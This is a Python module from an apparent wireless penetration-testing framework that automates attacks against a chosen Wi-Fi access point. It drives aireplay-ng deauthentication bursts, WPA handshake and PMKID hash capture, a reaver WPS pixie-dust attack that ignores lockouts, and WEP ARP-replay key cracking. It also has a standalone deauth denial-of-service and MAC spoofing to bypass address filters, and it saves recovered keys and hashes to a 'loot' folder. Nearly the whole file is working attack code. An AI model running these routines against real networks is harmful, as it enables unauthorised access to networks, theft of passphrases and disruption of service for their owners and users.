"""Per-target attack modules — real invocations of the standard toolchain.

Each function drives one documented technique against ONE operator-selected
target and returns a dict describing what was captured. Deauthentication is
always targeted and bounded (bursts of N frames), never an unbounded flood.
"""
import os
import glob
import time
import shutil
import signal
import subprocess

from . import ui, config
from .system import run


def _popen(cmd, logname):
    log = open(config.WORK_DIR / logname, "w")
    return subprocess.Popen(cmd, stdout=log, stderr=log, preexec_fn=os.setsid), log


def _kill(proc):
    try:
        os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
    except Exception:
        try: proc.terminate()
        except Exception: pass


def _targeted_deauth(mon, bssid, clients, count):
    """Send one bounded, targeted deauth burst (broadcast + known clients)."""
    run(["aireplay-ng", "--deauth", str(count), "-a", bssid, mon], timeout=15)
    for cl in clients[:5]:
        run(["aireplay-ng", "--deauth", str(count), "-a", bssid, "-c", cl, mon],
            timeout=15)


def _has_handshake(cap_glob):
    caps = sorted(glob.glob(cap_glob))
    if not caps:
        return False
    cap = caps[-1]
    # Prefer tshark eapol count if available; fall back to aircrack banner.
    if shutil.which("tshark"):
        rc, out, _ = run(["tshark", "-r", cap, "-Y", "eapol", "-T", "fields",
                          "-e", "wlan.fc.type_subtype"], timeout=20)
        if out.strip():
            # need at least message 2 and 3 for a usable handshake; heuristic >=2 eapol
            if len(out.strip().splitlines()) >= 2:
                return True
    rc, out, err = run(["aircrack-ng", cap], timeout=25)
    blob = out + err
    return ("1 handshake" in blob) or ("(1 handshake)" in blob) or \
           ("WPA (1 handshake" in blob)


def capture_handshake(mon, target, times):
    """WPA/WPA2: capture the 4-way EAPOL handshake, deauth-assisted."""
    ui.action(f"capturing WPA handshake on {ui.paint(target.essid or target.bssid, ui.C.cyan)}")
    os.makedirs(config.WORK_DIR, exist_ok=True)
    prefix = str(config.WORK_DIR / f"hs_{target.bssid.replace(':','')}")
    for old in glob.glob(prefix + "*"):
        try: os.remove(old)
        except OSError: pass

    dump, log = _popen(
        ["airodump-ng", "--ignore-negative-one", "-c", str(target.channel), "--bssid", target.bssid,
         "-w", prefix, "--output-format", "pcap", mon],
        f"hs_{target.bssid.replace(':','')}.log")

    deadline = time.time() + times["handshake_time"]
    rounds = times["deauth_rounds"]
    got = False
    try:
        with ui.Spinner("waiting for 4-way handshake (sending targeted deauths)") as sp:
            r = 0
            while time.time() < deadline:
                if r < rounds:
                    _targeted_deauth(mon, target.bssid, target.clients,
                                     times["deauth_count"])
                    r += 1
                    sp.set_label(f"handshake capture — deauth round {r}/{rounds}")
                time.sleep(4)
                if _has_handshake(prefix + "-*.cap"):
                    got = True
                    break
    finally:
        _kill(dump); log.close()

    caps = sorted(glob.glob(prefix + "-*.cap"))
    cap = caps[-1] if caps else None
    if got and cap:
        dest = _loot_copy(cap, f"handshake_{_safe(target)}.cap")
        ui.good(f"handshake captured → {ui.paint(dest, ui.C.green)}")
        return {"type": "handshake", "cap": dest, "captured": True}
    ui.bad("no handshake captured within the time limit")
    return {"type": "handshake", "cap": cap, "captured": False}


def capture_pmkid(mon, target, times):
    """WPA/WPA2: clientless PMKID capture via hcxdumptool → .22000 hash."""
    if shutil.which("hcxdumptool") is None or shutil.which("hcxpcapngtool") is None:
        ui.warn("hcxtools not installed — skipping PMKID attempt")
        return {"type": "pmkid", "captured": False}
    ui.action(f"attempting clientless PMKID on {ui.paint(target.essid or target.bssid, ui.C.cyan)}")
    out_pcap = str(config.WORK_DIR / f"pmkid_{target.bssid.replace(':','')}.pcapng")
    if os.path.exists(out_pcap):
        os.remove(out_pcap)

    # hcxdumptool flags vary by version; this form works for 6.x. Channel-locked.
    cmd = ["hcxdumptool", "-i", mon, "-o", out_pcap, "-c", f"{target.channel}",
           "--enable_status=1"]
    proc, log = _popen(cmd, f"pmkid_{target.bssid.replace(':','')}.log")
    try:
        with ui.Spinner("requesting PMKID from access point"):
            time.sleep(times["pmkid_time"])
    finally:
        _kill(proc); log.close()

    hashfile = str(config.WORK_DIR / f"pmkid_{target.bssid.replace(':','')}.22000")
    run(["hcxpcapngtool", "-o", hashfile, out_pcap], timeout=30)
    if os.path.exists(hashfile) and os.path.getsize(hashfile) > 0 and \
       _hash_matches_bssid(hashfile, target.bssid):
        dest = _loot_copy(hashfile, f"pmkid_{_safe(target)}.22000")
        ui.good(f"PMKID captured → {ui.paint(dest, ui.C.green)}")
        return {"type": "pmkid", "hash": dest, "captured": True}
    ui.bad("no PMKID obtained (AP may not expose one)")
    return {"type": "pmkid", "captured": False}


def attack_wps(mon, target, times, bruteforce=False):
    """WPS: reaver pixie-dust (fast, offline-ish); optional PIN bruteforce."""
    if shutil.which("reaver") is None:
        ui.warn("reaver not installed — skipping WPS attack")
        return {"type": "wps", "captured": False}
    ui.action(f"WPS pixie-dust against {ui.paint(target.essid or target.bssid, ui.C.cyan)}")
    cmd = ["reaver", "-i", mon, "-b", target.bssid, "-c", str(target.channel),
           "-K", "1", "-N", "-vv"]
    if not bruteforce:
        cmd += ["-L"]  # ignore lockouts for the quick pixie pass
    proc, log = _popen(cmd, f"wps_{target.bssid.replace(':','')}.log")
    pin = psk = None
    try:
        with ui.Spinner("running pixie-dust / WPS exchange"):
            deadline = time.time() + times["wps_time"]
            while time.time() < deadline and proc.poll() is None:
                time.sleep(2)
    finally:
        _kill(proc); log.close()
    try:
        blob = open(config.WORK_DIR / f"wps_{target.bssid.replace(':','')}.log",
                    errors="ignore").read()
    except OSError:
        blob = ""
    for line in blob.splitlines():
        if "WPS PIN" in line:
            pin = line.split(":")[-1].strip()
        if "WPA PSK" in line or "WPA2 PSK" in line:
            psk = line.split(":")[-1].strip().strip("'")
    if psk or pin:
        ui.good(f"WPS result — PIN={pin} PSK={psk}")
        return {"type": "wps", "pin": pin, "key": psk, "captured": True}
    ui.bad("WPS attack did not recover a PIN/PSK (AP may be patched or locked)")
    return {"type": "wps", "captured": False}


def attack_wep(mon, target, times):
    """WEP: fakeauth + ARP replay to gather IVs, then aircrack PTW."""
    ui.action(f"WEP IV collection on {ui.paint(target.essid or target.bssid, ui.C.cyan)}")
    prefix = str(config.WORK_DIR / f"wep_{target.bssid.replace(':','')}")
    for old in glob.glob(prefix + "*"):
        try: os.remove(old)
        except OSError: pass
    dump, dlog = _popen(
        ["airodump-ng", "--ignore-negative-one", "-c", str(target.channel), "--bssid", target.bssid,
         "-w", prefix, "--output-format", "pcap", mon],
        f"wep_{target.bssid.replace(':','')}.log")
    # associate + replay
    run(["aireplay-ng", "-1", "0", "-a", target.bssid, mon], timeout=20)
    arp, alog = _popen(
        ["aireplay-ng", "-3", "-b", target.bssid, mon],
        f"wep_arp_{target.bssid.replace(':','')}.log")
    key = None
    try:
        with ui.Spinner("collecting IVs + replaying ARP"):
            deadline = time.time() + times["wep_time"]
            while time.time() < deadline:
                time.sleep(8)
                caps = sorted(glob.glob(prefix + "-*.cap"))
                if caps:
                    rc, out, err = run(["aircrack-ng", "-b", target.bssid, caps[-1]],
                                       timeout=25)
                    k = _extract_wep_key(out + err)
                    if k:
                        key = k
                        break
    finally:
        _kill(arp); _kill(dump); alog.close(); dlog.close()
    if key:
        ui.good(f"WEP key recovered: {ui.paint(key, ui.C.green)}")
        return {"type": "wep", "key": key, "captured": True}
    ui.bad("WEP key not recovered in the time limit (need more IVs)")
    return {"type": "wep", "captured": False}


# ---- helpers ------------------------------------------------------------
def _extract_wep_key(blob):
    import re
    m = re.search(r"KEY FOUND!\s*\[\s*([0-9A-Fa-f:]+)\s*\]", blob)
    return m.group(1) if m else None


def _hash_matches_bssid(hashfile, bssid):
    mac = bssid.replace(":", "").lower()
    try:
        with open(hashfile, errors="ignore") as f:
            for line in f:
                if mac in line.lower():
                    return True
    except OSError:
        return False
    return False


def _safe(target):
    base = (target.essid or target.bssid).replace(" ", "_")
    return "".join(c for c in base if c.isalnum() or c in "_-")[:32] + \
        "_" + target.bssid.replace(":", "")


def _loot_copy(src, name):
    os.makedirs(config.LOOT_DIR, exist_ok=True)
    dest = config.LOOT_DIR / name
    try:
        shutil.copy2(src, dest)
    except OSError:
        return src
    return str(dest)


def deauth_dos(mon, target, times, duration=60):
    """Standalone targeted deauthentication against ONE selected AP.

    Bounded bursts (not an unbounded raw flood); scoped to the chosen BSSID and
    its observed clients. Intended to demonstrate availability impact / 802.11w.
    """
    ui.action(f"deauth (DoS) against {ui.paint(target.essid or target.bssid, ui.C.cyan)} "
              f"for ~{duration}s (Ctrl-C to stop)")
    deadline = time.time() + duration
    rounds = 0
    try:
        with ui.Spinner("sending targeted deauth bursts") as sp:
            while time.time() < deadline:
                _targeted_deauth(mon, target.bssid, target.clients,
                                 times["deauth_count"])
                rounds += 1
                sp.set_label(f"deauth bursts sent: {rounds} "
                             f"(AP + {len(target.clients)} client(s))")
                time.sleep(2)
    except KeyboardInterrupt:
        ui.warn("deauth stopped by user")
    ui.info(f"done — {rounds} bursts. 802.11w (PMF) would neutralize this.")
    return {"type": "deauth", "captured": False, "rounds": rounds}


def mac_spoof(iface, new_mac=None):
    """Randomize or set the MAC of `iface` (demonstrates ACL / filter bypass)."""
    import shutil as _sh
    run(["ip", "link", "set", iface, "down"])
    if _sh.which("macchanger"):
        if new_mac:
            run(["macchanger", "-m", new_mac, iface])
        else:
            run(["macchanger", "-r", iface])
    else:
        import random
        mac = new_mac or ("02:%02x:%02x:%02x:%02x:%02x" %
                          tuple(random.randint(0, 255) for _ in range(5)))
        run(["ip", "link", "set", iface, "address", mac])
    run(["ip", "link", "set", iface, "up"])
    rc, out, _ = run(["ip", "link", "show", iface])
    cur = ""
    for line in out.splitlines():
        if "link/ether" in line:
            cur = line.split()[1]
    ui.good(f"{iface} MAC is now {ui.paint(cur or '?', ui.C.green)}")
    return {"type": "macspoof", "captured": False, "mac": cur}


def krack_info(target=None):
    """KRACK (CVE-2017-1307x) is a client-side / patch-dependent key-reinstall
    attack; there is no reliable push-button automation. Point the operator at
    the reference PoC and the real mitigation (patch clients)."""
    ui.rule("KRACK — key reinstallation (informational)")
    ui.info("KRACK abuses the WPA2 4-way handshake state machine (replayed msg 3)")
    ui.info("to force nonce reuse on a CLIENT. It needs a channel-based MITM and a")
    ui.info("vulnerable, unpatched client — not a simple AP-side attack.")
    ui.info("Test a specific client with the reference scripts:")
    ui.info("  https://github.com/vanhoefm/krackattacks-scripts")
    ui.info("Mitigation: patch clients + APs (2017 fixes); WPA3-SAE is unaffected.")
    return {"type": "krack", "captured": False}
